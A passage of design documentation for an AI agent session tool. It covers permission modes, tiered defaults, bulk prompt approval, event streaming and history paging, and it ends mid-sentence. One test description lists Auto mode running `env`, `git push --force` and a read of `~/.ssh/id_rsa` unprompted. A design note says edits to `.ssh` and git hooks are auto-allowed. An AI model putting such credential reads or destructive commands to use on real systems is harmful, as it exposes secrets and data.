  - **A restart keeps it too (IMM-2641).** A person's `POST .../restart` records `summary.end_reason` `restart` (`SessionEndRestart`), and `keepsPermissionMode` reads it exactly as it reads `rollout`: the relaunch keeps the stored mode, writes no reset and no audit row. The person chose to restart, so Auto does not silently drop to Ask; the cause is recorded, never inferred. A token-created session is still never in Auto (a restart keeps whatever mode it had, Ask unless a person changed it). A stop followed by `POST .../resume` clears the reason, so that relaunch resets.
  - **Everything else still resets.** A redirect, a stored legacy `idle_timeout` (no longer written since IMM-2638), a harness that stopped responding (`lost`), an OOM (`out_of_memory`), a person's stop followed by `POST .../resume` (the stop writes `stopped`, the reopen clears the reason) and a summary that is absent or unreadable all relaunch in Ask. Token-created sessions never get Auto (IMM-2591 item 2 is unchanged; a rollout relaunch keeps whatever mode the session had, which for a token's session is Ask unless a person changed it).
  - **Tests.** `server/permissionmode_rollout_test.go` (the sweep through the fake store, Auto and Auto-accept edits kept, no audit row, each non-rollout reason reset, stop and resume reset, token session held, unreadable summary, shutdown naming the reason, the never-Hello carry) and the sweep's SQL in `db/sessions_test.go` (Postgres, CI only).
- **Turning Auto off** takes effect on the next call. A prompt Auto already allowed stays allowed.
- **Other open clients** see the badge change without a push: the mode is on the session read, which every open client re-reads on its poll (every second, or every 5 seconds while the event stream is open). A pushed event is a possible follow-up, not built.
- **UI.** Since IMM-2586 Auto is not in the session header. It is one small icon button in the comms area's single status line (`PermissionModeControl.svelte` inside `StatusRow.svelte`), named "Permission mode: Ask" or "Permission mode: Auto" with a 44px target on an open session, and an **Auto** chip beside it that stays visible at every width while Auto is on (also on a closed session, where there is no button). Turning Auto on asks first in a dialog that says what it does, turning it off is one tap. The project's settings page, Permissions, has the default (Ask or Auto, with the same confirm).
- **Tests.** `server/permissionmode_test.go` and `server/permissionmode_reset_test.go` (IMM-2591 token and relaunch tests) (IMM-2622: Auto runs a parse failure, `env`, `git push --force` and a Read of `~/.ssh/id_rsa` with no prompt, each still in the stream; the real hub and the fake harness: pending prompts released, later calls never held, the stream showing every call, the project default copied only to new sessions, auth, audit, an unreadable mode asking, the sweep catching a change made elsewhere, a question left alone), `db/permission_modes_test.go` (Postgres, CI only), `harnesses/claude/src/runner.test.ts` (AUTO echoed in the resolution), UI in `PermissionModeControl.test.ts`, `DefaultPermissionMode.test.ts`, `SessionHeader.test.ts`, `PermissionPromptAlwaysAllow.test.ts`, `agentEvent.test.ts` and `api/index.test.ts`.

## Default permission mode at the install, organization and project (IMM-2928)

A new session starts in the **nearest tier that is set**: its project's own default, else its organization's, else the install's, else Ask. The owner's request (2026-12-01): let new sessions always start in `auto`.

- **Stored.** Migration 000076 (renumbered from 000072 at land: 000072 to 000075 are IMM-2921, IMM-2893, IMM-2892 and IMM-2927). The project tier keeps `project_permission_modes` (IMM-2581): a row is the project's explicit choice and **no row now means inherit**, where it used to mean Ask (the effective mode of an existing project is unchanged until an organization or the install sets one). The organization and install tiers are a nullable `default_permission_mode text` column (CHECK: ask, accept_edits or auto) on `organization_settings` and `install_settings`, the rows that already hold each tier's default provider and project limit, `NULL` meaning inherit. A column rather than a new table follows the project limit (migration 000059): the keys exist already, nothing new can disagree with them, and the writers of the provider default and the limit name their own columns, so none of them clears this one. The project tier is not moved into a column because its table carries the audit's `previous_mode` and `set_by`.
- **Resolved in Go.** `GetPermissionModeDefaults` returns the three tiers' own values in one query and `resolvePermissionDefault` (`server/permissionmode.go`) picks the nearest set one, so the order is one tested function. A project's own `ask` beats an inherited `auto`. A session row copies the result at create, with `set_by` `project default`, `organization default` or `install default`; Ask copies nothing (no row is Ask).
- **Routes.** Project: `GET`, `PUT` and (new) `DELETE /api/v1/projects/{projectID}/permission-mode`; organization: `GET` and `PUT /api/v1/orgs/{orgID}/permission-mode`; install: `GET` and `PUT /api/v1/admin/permission-mode`. A `PUT` takes `{"mode": "ask" | "accept_edits" | "auto" | null}` and null clears (the project's `DELETE` does the same). Every answer has `mode` (what a new session gets there), `source` (`project`, `organization`, `install` or `default`), `own_mode` (null when the tier is unset) and `inherited_mode` / `inherited_source` (what `mode` would be if the tier were unset, which the UI prints as "Inherit (auto from organization)"). A write also says `previous_mode` (`inherit` when the tier had none).
- **Who may set it.** The right to store an always-allow rule at that tier, because turning Auto on for every project is that decision: the organization's is `OrganizationPermissionRules: Read` / `Create` (an Organization Admin or Owner, which `docs/roles.md` lists), the install's is `InstallPermissionRules: Read` / `Create` (the global Admin), the project's is as before (`PermissionPrompts: Answer`, plus `PermissionRules: Create` for anything but Ask). Every write at the organization and install tiers, including null, needs Create, because inheriting can land on Auto; the project's `DELETE` needs `PermissionRules: Create` for the same reason. No role fixture changed (the permissions existed), so `role-permissions.json` is as it was. A token of any kind is refused at the organization and install routes and holds none of these at the project's.
- **A project may be more permissive than its organization.** Yes. The right to set it is the right a person already needs to turn Auto on in that project's sessions one by one (`SetSessionPermissionMode`), so a project default grants nothing a Project Manager did not have, and refusing it would only make them do it per session. Ask is always settable (the safe direction), including to override an inherited Auto.
- **The default is capped by what the creator may hold (owner decision, 2026-12-01).** "A default never gives a user a mode they could not choose themselves." At create, if the effective default is anything but ask and the creator lacks `PermissionRules: Create` in the project (`mayHold`, the same check the switch route makes), the session starts in **ask** instead. The reason is stored in the session's mode row, which is written even though ask is otherwise "no row": `set_by` reads `organization default (capped: needs permission)` (or `project default ...`, `install default ...`). It is in `set_by` rather than a column because `set_by` already says why a row has its mode, no migration is needed for one flag, and any later change of the mode rewrites `set_by`, which clears the mark exactly when it stops being true. The session read says so: `permission_mode_capped` (started in ask because of the cap) and `permission_mode_locked` (the caller lacks the right, so a switch to auto or accept_edits would be 403; advisory, the API decides). The creator is still refused the switch (`SetSessionPermissionMode`, unchanged). The cap is at create only: a later change of a default or of a person's rights moves no running session. A token never takes a default, as before. Every role that can start a session in the stock roles (Contributor and up) holds the right, so the cap bites for custom roles and bindings; the tests use a grant fixture for the limited creator. UI: the session's mode control (`PermissionModeControl.svelte`) disables "Turn on Auto" and "Auto-accept edits" with a hint when locked, and a capped session reads "Manual (Auto needs permission)".
- **Workflow runs (IMM-3235).** A workflow run may be started in a chosen mode (`permission_mode` on `POST .../workflow-runs`, `docs/workflows.md`, *Runs*). Every step session of the run and of its child runs then starts in it through `startPermissionMode`, audited like an explicit mode on create with `set_by` `workflow run` and the run's starter as the audit actor, instead of taking the default. The start needs `PermissionRules: Create` for anything but Ask (403), a personal token may name only Ask, and the right is checked again at each step session: a starter who lost it gets Ask with `set_by` `workflow run (capped: needs permission)`, and the run goes on. A run a signed-in person starts with no mode is unchanged: each step session takes the effective default, capped as above. A run a personal token starts with no mode stores Ask (IMM-3242), so neither its steps nor its child runs inherit the default, as a project token's session create does not.
- **Project rows set to ask are explicit overrides.** A project whose own default is `ask` (a row in `project_permission_modes`) blocks an inherited `auto` from its organization or the install; only clearing the row (`DELETE`) makes the project inherit again.
- **Explicit mode on create.** `POST .../sessions` takes an optional `permission_mode`. It wins over every default (Ask over an inherited Auto, Auto over a default of Ask), is audited like a later change (`session <id>: ask -> auto`), needs `PermissionRules: Create` for anything but Ask (403 before anything is stored), is part of the idempotency digest, and is **refused outright for a token** other than Ask: a token acts as the person who minted it, who may hold the right, so the check is on the token and not on the person.
- **Where the default is read.** At create, and nowhere else (`SessionAPI.inheritDefaultPermissionMode`).
  - **Resume and relaunch never read it and never move a running session.** A default changed later moves no session that exists (the session row is a copy). A relaunch still resets to Ask (IMM-2591), a rollout or restart still keeps the stored mode (IMM-2635, IMM-2641), and neither consults the defaults.
  - **Dispatched sub-agents do not take the effective default.** A child copies its parent's mode and is never wider (`createChildSession`, unchanged), so a parent in Ask starts Ask children under an Auto project. The parent's mode is what the person chose for that run; the default is only the starting point for a session a person starts.
  - **A session a project token creates never takes a default** (IMM-2591, unchanged for the new tiers): it starts in Ask whatever the three tiers say.
- **Audit.** A change is `permission_mode` in the audit of its tier: `project_audit_events` (action `set`, or `delete` for a clear), `organization_audit_events` (`set`, `delete`) or `instance_audit_events` (`patch`, `delete`), subject `project default: ask -> auto`, `organization default: inherit -> auto`, `install default: auto -> inherit`. Only a change is audited, and the project's first write of a row always is one (`inherit -> ask` even when the mode is Ask), because the effective mode may have moved. The organization and install writes run in a transaction under a row lock (the organization's) or an advisory lock (the install's, which may have no row yet) so each audit row names the mode its own change replaced.
- **UI.** `DefaultPermissionMode.svelte`: a "Default permission mode" select whose first option is Inherit, labelled with what it gives, then Ask, Auto-accept edits and Auto; Auto, and Inherit when it would land on Auto, ask first. It is in the project's settings (Permissions), the organization's Permissions tab and the Admin page's Permissions tab.
- **Tests.** `server/defaultpermissionmode_test.go` (resolution, the issue's scenario, explicit mode, token, running sessions, the project routes), `server/tierpermissionmode_test.go`, `cmd/huddle-go/tierpermissionmode_test.go` (the permission matrix over the real roles), `db/default_permission_mode_test.go` and `db/permission_modes_test.go` (Postgres, CI), and `DefaultPermissionMode.test.ts` with the Admin and organization page tests.

## Permission modes: Auto-accept edits (IMM-2579)

The middle mode, `accept_edits`, between Ask and Auto: **a Write, Edit, MultiEdit or NotebookEdit whose target is inside the session's working directory runs with no prompt, and every other call is asked as in Ask.** It is set, shown, inherited and audited like Auto (same routes, same audit rows, subject `session <id>: ask -> accept_edits`, migration 000024 widens the CHECK constraints on both mode tables and their previous-mode columns; its Down puts any `accept_edits` row back to `ask` first).

- **Where it is decided.** In `autoAllowPending` (`server/permissionmode.go`), the same server-side answerer as Auto, with the rule itself in `server/autoedits.go` (`acceptEditsAllows`). The server reads the stored mode afresh each time, so the harness learns nothing new about the mode.
- **What "inside" means, checked twice.** Huddle cannot see the harness container's filesystem, so a symlink in the path is invisible to it. (1) By text, on the server: the path is absolute, has no `..` segment at all (not even one that cancels out), and after cleaning is strictly under the working directory the agent reported (`Node.Cwd`, from `WorkspaceChanged`). A sibling sharing a prefix (`/workshop` for `/work`) and the directory itself are outside. (2) By the harness's own resolution: for a file-edit call the harness sets two new fields on `PermissionRequested`, `target_real_path` (the real path the edit would write, every symlink followed; a file not yet created resolves through its nearest existing parent) and `cwd_real_path`, and Huddle requires the first to be strictly under the second. The Claude harness does this in `harnesses/claude/src/editpaths.ts`. A harness that sets neither (any other harness, a relative path, a dangling symlink, an unresolvable cwd) gets no edit allowed: they are asked. Clones (IMM-3055): the same two checks accept a target strictly under one of the session's own clone folders (`/repos/<folder>` from `repoClones`, held by the server on the run, never from the harness) when the real target is strictly under that folder and the harness's `target_root_real_path` equals the folder exactly (a symlinked folder or an old harness that does not send it is asked). Not covered: a symlink swapped in between the harness's resolution and the tool's write, which is a race inside the agent's own container, and an edit made through Bash (not an edit tool here, so asked).
- **No credential-path list.** A Write to `.ssh` or `.aws` inside the working directory is allowed like any in-directory edit (IMM-2622). A non-edit tool is asked without a notice, and so is an edit outside the directory: that is the mode working as named.
- **No config-path rule (IMM-2622, owner decision 2026-11-22).** The review of #338 had added a rule that asked for an edit under `.git` or `.claude`, or to `.mcp.json`, `.envrc` or `.gitmodules`, with an `auto_skipped` notice (`editConfigPathReason`). It is gone: an edit inside the working directory is allowed wherever it lands, including a git hook, which the owner accepted. The containment checks (absolute path, no `..`, strictly inside by text and by the harness's real path) are unchanged, so an edit outside the directory or through a symlink that leaves it is still asked.
- **Recorded.** The decision is a normal allow with `answered_by` **`PERMISSION_ANSWERER_AUTO_EDITS`** (additive enum value 5), so the stream carries the usual `permission_requested` then `permission_resolved` pair and the log tells the two Auto modes apart. The UI row reads "Allowed by Auto-accept edits".
- **Pending prompts.** Switching to `accept_edits` allows the held prompts that qualify and reports them in `allowed_pending`. The mode is read again before every send after the first, so changing it mid-loop stops the rest.
- **Inheritance.** Relaunch resets to Ask (audit row by `relaunch`, `accept_edits -> ask`), and a session a project token creates never inherits a project default of `accept_edits`: both paths take any non-Ask value, not only Auto. A project default may be `accept_edits`.
- **Rights.** The same as Auto (IMM-2591): turning `accept_edits` or Auto on, or making either the default, needs `PermissionRules: Create` as well as `PermissionPrompts: Answer`; going back to Ask needs Answer alone. A Contributor holds both.
- **UI.** The status-row button (`PermissionModeControl.svelte`) is named "Permission mode: Ask", "Permission mode: Auto-accept edits" or "Permission mode: Auto". A tap opens a small dialog: from Ask it offers Auto-accept edits and, behind its own red button, Auto; from Auto-accept edits it offers Ask and Auto; from Auto one tap still turns it off. A chip beside the button ("Auto edits" or "Auto") stays visible at every width while a non-Ask mode is on. The project settings page lists it as a third default.
- **Tests.** `server/autoedits_test.go` (the rule call by call, then end to end through the fake harness with `FAKE_CWD`: allowed inside, asked outside and through a symlink, `.git/hooks/x` inside allowed, the re-read, rights, token and relaunch), `harnesses/claude/src/editpaths.test.ts` and a mapper test, `db/permission_mode_accept_edits_test.go` (Postgres, CI only), and the UI tests of the control, the project default and the answered row.

## Allow all pending prompts (IMM-2582)

When a session holds more than one pending permission prompt, the comms area (`FollowUpBox.svelte`, under the waiting bar that names the prompts, not in the one-line status row) shows **Allow all (N)**. One tap opens a list of exactly the N tool calls it would allow (the tool and its command, path or address; an input the harness cut shows its start followed by "(truncated)"); **Allow all N** in that list allows them, **Cancel** sends nothing. The owner's request (2026-11-21), with Auto mode (IMM-2581) the other half. Allow all is a person approving, so it does not go through Auto's deny list (IMM-2591): a person may allow a call the deny list holds.

- **No new server route.** The control calls the existing per-request answer route (`POST .../permissions/{requestID}`, `{"allow": true}`) once for each listed prompt, in order (`allowAll` in `ui/src/lib/allowAll.ts`). A batch route was not added because looping is neither unsafe nor racy: the hub records the first answer to a request under its lock and refuses a second (`hub.ErrNotPending`, 409), so a request answered meanwhile, by a person, Auto mode or the timeout, cannot be answered twice or wrongly, and each answer is checked and audited by the route a single Allow goes through. A batch that let the server choose the set would also be the worse design: it could allow a prompt that arrived after the person confirmed, which they never saw. The list is fixed when the confirm opens and only those requests are sent.
- **Stale requests are skipped and reported.** A send counts as allowed only if the controller's answer says it sent (`answerPrompt` resolves false when no session is open, and then it is reported as not allowed). A request that is no longer pending (404 or 409: answered elsewhere, or its agent ended) is counted as skipped, not as an error: "Allowed 2. 1 no longer waiting, skipped." Another failure is reported against its request and the rest carry on.
- **Permission.** `PermissionPrompts: Answer`, the same as Allow, because each call is that route. A 403 stops the run (every later call would be refused too) and the answer says so, so nothing is silent. Project tokens are as they are for Allow.
- **Which prompts.** Every unanswered prompt of the session's agents, sub-agents included. Questions are not prompts and are not touched. A prompt that arrives after the list opened is not in it.
- **Tests.** `ui/src/lib/allowAll.test.ts` (several allowed together in order, a stale one skipped, a 403 stopping, other failures, the summary lines), `ui/src/lib/components/sessions/AllowAll.test.ts` (shown only for two or more, the confirm lists exactly what is sent, Cancel sends nothing, the set is fixed when the list opens), `ui/src/lib/components/SessionHeader.test.ts` (placement in the comms area, not the header). The route's own permission and 409 are tested in `server/sessionpermissions_test.go`.

## Event stream (IMM-2407)

`GET /api/v1/projects/{projectID}/sessions/{sessionID}/events/stream`
replaces polling `.../events` every second. It is a sibling of `.../events`
(the same resource in another representation), takes the same permission
(`AgentMessages: Read`, project tokens included, `ReadOwn` callers only their own
sessions, 404 for another project's) and is handled by
`SessionAPI.StreamEvents` in `server/sessionstream.go`. It is a Huma
operation (`huma.StreamResponse`), so it goes through the same guard,
slug resolution and OpenAPI document as every route; `Operation.EventStream`
makes the served document say `text/event-stream` on its 200.

- **Start.** `after_seq` (default 0) or the `Last-Event-ID` header; the header
  wins, because an `EventSource` reconnects with it while its URL keeps the
  original `after_seq`. A header that is not a seq is 400.
- **Batches** (IMM-2409). The backlog is read in pages and flushed in
  batches of at most 2 MiB of stored event bytes (the same budget as
  `.../events`): a batch stops before the event that would pass it, always
  holds at least one, and the next batch reads on from the last seq sent, so no
  event is skipped or repeated. Tool input and output make single events up to
  about 32 KiB.
- **Frames.** Each event is `id: <seq>` and `data: <the LabEvent JSON object
  that .../events returns for it>`, with no `event:` field, so `onmessage`
  receives it. A first `retry: 2000` tells the browser the reconnect delay. A
  `: keep-alive` comment goes out every 15 seconds. `event: end` with
  `{"status":"<stored status>"}` closes the stream (`deleted` once the session's row is gone, IMM-2449); `event: error` carries `{"reason":...,"retry":bool}` and closes the stream:
  `unauthorized` (retry false), `shutdown` and `stream_failed` (retry true,
  reconnect with `Last-Event-ID`). `event: skipped` is a placeholder for a
  stored event whose JSON does not decode (logged, the cursor moves past it, so
  a reconnect does not loop on it).
- **No gap, no duplicate.** The stream is a cursor over the stored events plus a
  wake-up. It subscribes to the broker BEFORE it reads the backlog, reads pages
  of 500 after its cursor, and re-reads whenever woken, so an event stored
  between the read and the wait is not missed; a row at or before the cursor
  is never sent. What it sends is read from the store, never copied from the
  run's memory, so it always matches `.../events`.
- **The broker** (`eventBroker`, held by the runner) only says "events were
  stored for session X": the run's `flush` calls `notify` after every
  write, and the run's exit calls it again so a stream sees the final status.
  A signal never blocks and two signals before the stream looks are one read.
- **Not live here.** A store poll every 2 seconds backs the wake-up, so a run on
  another server, or a lost signal, still streams, at that latency.
- **Ending.** Liveness is decided before each read: the session is live
  while its run is in flight on this server, or its stored status is `running`.
  When it is not live, the stream sends what is left and then `end`. So an
  `idle` session with a run in flight keeps the stream open for the next
  message; an `idle` one with no run here (after its harness ended) ends it, and
  a client that sends a message opens a new stream from its last id. The server
  also stores events for such a session on its own (a goal notice, the prompt it
  sends for a goal, another person's message), and an ended stream cannot carry
  them, so the web client keeps reading an open session that is not live every 3
  s (`IDLE_WATCH_MS`, IMM-3074) and opens a stream when that read finds a run.
- **Re-authorization.** The stream outlives the request that was authorized, so
  on every heartbeat (15s) it replays the request's Cookie and Authorization
  headers through the same session middleware, bearer middleware and guard
  (`NewStreamReauth` builds a one-route router over the same `Access` and
  session store, whose handler runs the stream's own session lookup, so
  ReadOwn holds). A 4xx ends the stream with `unauthorized`: a revoked or
  expired token, a signed-out session, a blocked user, a removed role binding.
  The check is due every 15s and is made on every pass of the stream's loop,
  not only on the heartbeat branch, so constant event flow cannot starve it. A
  5xx (a store outage) is no verdict: the stream goes on and asks again, but
  four in a row (a minute) end it with `{"reason":"unauthorized","retry":true}`.
  The replay is read-only: core's session middleware only calls
  `SessionStore.Get` (`redis.Store.Get` is a plain GET, no EXPIRE, so no sliding
  expiry), and the bearer middleware skips its `last_used_at` write for a
  replay (`readOnlyAuth`), so an open stream keeps neither a session nor a
  token alive or looking used; a token's `expires_at` is fixed. A route without the replay handler refuses to open (503).
- **Shutdown.** Core's `http.Server` has no `BaseContext`, so `Shutdown` does
  not cancel a request's context and would wait on open streams. Each stream
  also watches the session runner's base context (the serve context's
  child, cancelled with it) and ends with `shutdown`.
- **Limits.** At most 20 open streams per user or project token (429 above).
  A client that goes away cancels the request context: the subscription and
  the user's slot are released (no goroutine is left behind).
- **Proxies.** The response sets `X-Accel-Buffering: no` and
  `Cache-Control: no-cache, no-transform`, which is how ingress-nginx is told
  not to buffer it; no ingress annotation is needed, and the 15 second
  keep-alive stays under nginx's 60 second read timeout. The Go server has no
  write timeout (core sets only `ReadHeaderTimeout`), so a long stream is not
  cut.
- **Scale.** The broker is in memory and dev and prod run one API replica. A
  second replica would receive wake-ups only for runs on its own server and
  fall back to the 2 second poll for the rest; making them prompt means
  publishing `notify` over Redis pub/sub or Postgres `LISTEN/NOTIFY`.
- **`last_seq`** (IMM-2467). The session read (`GET .../sessions/{id}`, with or
  without `since`) carries `session.last_seq`, the highest stored event seq
  (one `MAX`, `LastSessionEventSeq`; 0 for none). A client that follows the
  stream opens it with `after_seq` set to it instead of replaying the history;
  an event stored after the read is still sent, because the stream sends every
  stored event after its cursor. It is the stored maximum and not the run's
  in-memory counter, so an event not yet written is sent once stored and never
  skipped. A server older than the field omits it, and the Go client then polls.
- **Go client** (IMM-2467). `WaitForReply` and `Watch` (and their Async forms)
  follow this stream instead of polling, in `client/sse.go`. The reader resumes
  after a drop with `Last-Event-ID` and `after_seq`, waits the server's `retry`
  (default 2s, doubled per failure in a row up to 30s), drops events it has
  already seen, treats `: keep-alive` as liveness (a connection silent for 45s,
  three beats, is dropped and reopened), moves its cursor past an
  `event: skipped`, stops on `event: end`, reconnects on `event: error` with
  `retry` true and returns a `*client.StreamError` for `retry` false. It falls
  back to polling on a 404, 405 or 501 (no route, or an older server), a 429
  (the 20-streams-per-actor cap, which one project token shares across all its
  calls), an answer that is not `text/event-stream`, or 90 seconds of failures in a row (a deploy's restart is shorter); a
  401 or 403 is returned, since a poll would meet it too. See
  `client/docs/waiting-and-watching.md`.

**The UI follows the stream (IMM-2408).** The Sessions page
(`ui/src/lib/components/sessions/`) opens the stream after its first
read of a live session, at the last seq it holds
(`eventStream.ts`, `SessionController.openStream`). It is the same-origin
`EventSource`, so cookies go with it, and the organization goes as the
`organization` query parameter because an `EventSource` cannot set the
`Huddle-Organization` header. Events are appended by seq, each at most once
and in order (the stream and a REST page may overlap). The stream carries
row, messages and queue on the same stream (IMM-2648, below), so a stream that is up
makes no timed read at all. `event: end` closes the stream and reads once more. `retry:false` errors (unauthorized)
stop the page with a sign-in message; `retry:true` ones, and a dropped
connection, reconnect after 2 s (4 s for the next in a row) from the last
seq. Three failures in a row, no `EventSource`, or a constructor that
throws, fall back to polling every second, doubling after each failed read
up to 30 s and back to 1 s on success; the stream is tried again 30 s later.
A session that is not live is read every 3 s by the same controller (not
for a gone one; doubling after failed reads), so server-originated events show
without a reload. `skipped` frames only advance the cursor. Closing or switching the
session closes the stream. Tests: `sessionStream.test.ts`.

Tests are in `server/sessionstream_test.go`.

### Session state on the stream (IMM-2648)

The stream used to carry events only, so the open session re-read the row, the
messages and the queue over REST every 5 seconds and shortly after each event.
With `?state=true` (the UI always sets it; a stream without it is unchanged, so
other clients such as the Go client see no new frames) it also sends three typed
events, none with an `id:` line, so `Last-Event-ID` is still the seq of the last
stored event and a resume is unchanged:

| `event:` | `data` | the client |
|---|---|---|
| `session` | `{"session":..., "view":...}`, the row (status, permission mode, title, summary, context fill) and the live agent tree, as `GET .../sessions/{id}` returns them | replaces `session` and `view` |
| `messages` | `{"messages":[...]}`, every message as that GET returns them (queued flag, mentions, replies); with `delta=true` see Message deltas below | replaces the messages |
| `queue` | `{"sig":"<hash>"}`, the queued messages or the status their flags follow changed | reads `GET /api/v1/requests?session_id=` once: the flags depend on who asks, so they are not broadcast |

- **When they are sent.** After every pass over the stored events (so on connect,
  on a broker wake-up and on the 2 second store poll) the stream reads the
  session as the GET does, and sends each event whose content differs from
  what this stream last sent. All three go once on connect, because a
  reconnect may have missed any change. A pass that changed nothing sends no
  event, with one carve-out: the summary's `wall_time_ms` and `total_time_ms`
  are sent but left out of the `session` change test, because they differ
  at every read of a live run and would otherwise send a full frame on every
  wake and poll. (The UI shows neither.) The final state goes before
  `event: end`, so the client's last read is the state it already holds. A pass
  reuses the row the liveness check already read when there was one; with a run
  in flight here it reads the row once. No run counter says that the view, the
  permission prompts and the messages are all unchanged (the run's `ops` and
  `seq` are drained at each flush and do not cover the in-memory view), so a pass
  with a run in flight does the full read.
- **When the change is stored.** The run's writer already woke the broker after
  storing a batch and at exit, which covers status, turns, messages sent to a
  run and the live view. The routes that change a session without a run write
  wake it when they return (`SessionAPI.wakeStream`, deferred first in:
  resume, restart, dismiss, rename, process next, send now, redirect, cancel
  turn, compact, dismiss agent, set permission mode, answer a permission or a
  question). The send and stop routes need none: the run wakes the stream
  itself (removing them failed no test). Participant routes (join, leave,
  invite, remove) are not wired because the state carries no participants. A
  stream is only open while the session is live: an idle session's stream ends
  at once (see Ending above), so another participant's change on an idle session
  shows at the next send or `reread`, as it did before. A change made by a route
  not on that list, or by another server, reaches a live session's stream at
  the 2 second store poll.
- **Permission.** `state=true` needs `AgentConversations: Read` in the project
  as well as `AgentMessages: Read`: a role with Messages but not Sessions
  gets the events stream and a 403 for `state=true`. The check is made when the
  stream opens and on every re-check (`NewStreamReauth`'s handler runs it too),
  with the same authorizer and role table that gate project files.
- **Client.** `SessionController` removed `STREAM_REFRESH_MS` and the
  event-kind re-read (`REFRESH_KINDS`). While a stream is up the poll chain
  holds no timer. It reads on a request (`reread`, a Resume, a Restart), after
  `event: end` and when the stream is given up, which falls back to the 1 second
  poll as before (no `EventSource`, a constructor that throws, three failures
  in a row), with the stream tried again after 30 seconds.
- **Cost.** One session read (a handful of queries) per wake-up and per
  2 second poll for each open stream. Several streams of one session each
  do their own.
- **Not carried.** Participants and invitations are not part of the state; they
  are read when the session opens and after a mention.

Tests: `server/sessionstreamstate_test.go` (the connect snapshot, a
rename, a message mid-turn with its queue change, a stop before `end`, an
unchanged wake-up sending nothing, `Last-Event-ID` with state) and
`sessionStream.test.ts` (a fake `EventSource` and counting reads: no
timed request over five minutes, then a status change, a renamed title,
another participant's message and a queue change each applied without a read,
the fallback poll with the stream unavailable).

### Message deltas (IMM-2658)

The `messages` event above carries every message, and a message's `reply` is up
to 256 KiB, so each send, consume or completion cost the whole history on every
open tab. `?state=true&delta=true` (the UI sets both) sends the list once and
then only what changed. Without `delta=true` nothing changes: every `messages`
event is the whole list, so an older client keeps working.

| `event:` | `data` | the client |
|---|---|---|
| `messages` | `{"v":N,"messages":[...]}`, every message, sent once on connect and again whenever a message it was sent is gone (the list shrank) | replaces the list, and holds `v` |
| `messages_delta` | `{"v":N,"prev":N-1,"messages":[...]}`, only the messages that are new or differ from what this stream last sent, each as GET returns it | merges them by `n` (replacing, keeping `n` order) and holds `v`, if `prev` is the `v` it holds |

- **Versions.** `v` counts the stream's messages frames from 1 on each
  connection; a delta says which version it applies to in `prev`. No frame is
  sent when nothing changed, so `v` only moves with a frame. It is per
  connection and is not stored, so a reconnect starts again at `v` 1 with the
  full list, which is how a client that missed anything recovers.
- **Out of order, repeated or missed.** Within one connection frames arrive in
  order. A delta whose `v` is not above the held `v` is a repeat and is
  ignored. A delta whose `prev` is not the held `v` means a frame was missed:
  the client keeps its list, reopens the stream (`SessionEventStream.resync`,
  from its last seq, without counting a failure), and the connect sends the
  full list. It does not read REST for this: the reconnect's full frame is the
  same read. A REST read that replaces the list in between does no harm, since
  a delta replaces whole messages by `n`.
- **Cost.** The size of a frame is the size of what changed. Measured by
  `TestMessageFrameSize` for 200 messages each with a 20 KiB reply: a full
  `messages` frame is 4,153,896 bytes, and the delta for one completed message
  is 20,801 bytes (0.50%). The server still reads the whole list each pass and
  hashes each message to find what changed; sharing one read across streams of a
  session is not done.

Tests: `server/sessionstreamdelta_test.go` (framing and versions, the shrink
and the unchanged pass, the frame size, the wire: connect, delta, reconnect and
a stream without `delta`) and `sessionStream.test.ts` (merging a completion, a
send and a consume into the list a fresh read gives, a repeat, a gap and the
resync, a server with no `v`).

## Recent history first (IMM-2585)

A session no longer loads its whole history on open. It opens on its last 120 minutes of events,
measured back from its newest event (not from now, so a session idle for days opens on its last
stretch), and loads the previous 120-minute stretch each time the reader scrolls to the top.

**The backward read.** `GET .../sessions/{id}/events?before_seq=N&window_seconds=W&limit=L` returns
the events with `seq < N` whose `received_at` is within `W` seconds of the newest event before `N` (the
anchor; an event exactly `W` back is out), at most `L` (default 500, at most 1000), oldest first. A
stretch cut by `L` or by the 2 MiB budget keeps its newest events, so the next read continues from the
oldest returned. `has_older` is true when an event is stored before the oldest returned; `next_after_seq`
is the newest seq returned (0 for none). `before_seq` and `window_seconds` (at most 604800) are used
together, not with `after_seq` (400 otherwise). Same permission, project scoping and 404 as the forward
read, which is unchanged (ActivityPanel, the Go client and the stream backlog still page forward).

**A session open for a day stays the size of one just opened (IMM-2823).** While it streams, the session page holds at
most `LIVE_EVENTS_CAP` (1000, one stretch) events plus `LIVE_EVENTS_SLACK` (500): past that the oldest are dropped back to
1000 (`trimHeld` in `sessionState.ts`), `has_older` is set so scrolling to the top loads them again, and `windowStart`
moves up to the oldest held, so what comes back that way is history and is not read out by the live region. A stretch
the reader loads by scrolling up raises the bound by its size, so it is kept until another 500 newer events have
arrived past the raised bound. If a trim drops the oldest held while that read is out, the page would end short of
what is held, so it is discarded and read once more from the new oldest. A reader who
has scrolled up keeps their place when the oldest go (`SessionThread`: the first entry on screen is measured before the
change and put back after it). Streamed events are applied in batches, at most `STREAM_BATCH_MS` (100 ms) after the
first, or at once when `STREAM_BATCH_MAX` (500) have queued: each append re-derives the thread, and a phone waking
after hours is sent every event since on reconnect. Rows equal in value to the ones shown keep their object
(`keepUnchanged`, used by `SessionStream`), so an arrival renders only new and changed rows rather than every row held
again. Before this a tab left open on a busy session held every event it
had streamed, re-derived all of them per event, and stopped answering within the day.

**An idle gap costs one request.** The anchor is the newest event stored before `before_seq`, so a stretch
that ends at an idle week starts at the event before it, not at `before_seq`'s own time.

**Heartbeats are not history (IMM-2830).** The backward read leaves `heartbeat` events out of the rows, the
anchor and `has_older`. A harness that stays up stores one every few seconds, so a session left running for
hours ends in thousands of them behind its last message; counted, they filled the newest stretch and every
stretch back from it, and the thread opened empty with "Load earlier history" returning only more heartbeats.
The forward read and the stream still carry them.

**Indexes** (`ListSessionEventsBefore`, `SessionHasEventsBefore`). Heartbeats are left out of every
step (IMM-2830), and migration 000056 adds two partial indexes with `WHERE kind <> 'heartbeat'` so no step
walks a run of them: `session_events_history_seq_idx (session_id, seq)` and
`session_events_history_received_idx (session_id, received_at, seq)`. The anchor, the newest non-heartbeat
event before `before_seq`, is one probe of the first. The window's floor, the newest non-heartbeat event at or
before `anchor - window`, is one probe of the second: without an index on `received_at` it would walk every
event of the window, which for a busy session is the scan this exists to avoid (migration 000021's
`session_events_received_idx`, renamed in 000032, is the same index without the filter, and these queries no
longer read it). The events are then a range of the first index between the floor and `before_seq`, newest first
with the row limit, so the query reads at most `limit` rows however long the session or however many heartbeats
it holds. `has_older` is one more probe of the first. An index adds a write to every non-heartbeat event insert
(a heartbeat adds none to these two), and each is created without `CONCURRENTLY` (goose runs a migration in a
transaction), so event inserts wait while it builds; that is acceptable while the table is small and the data
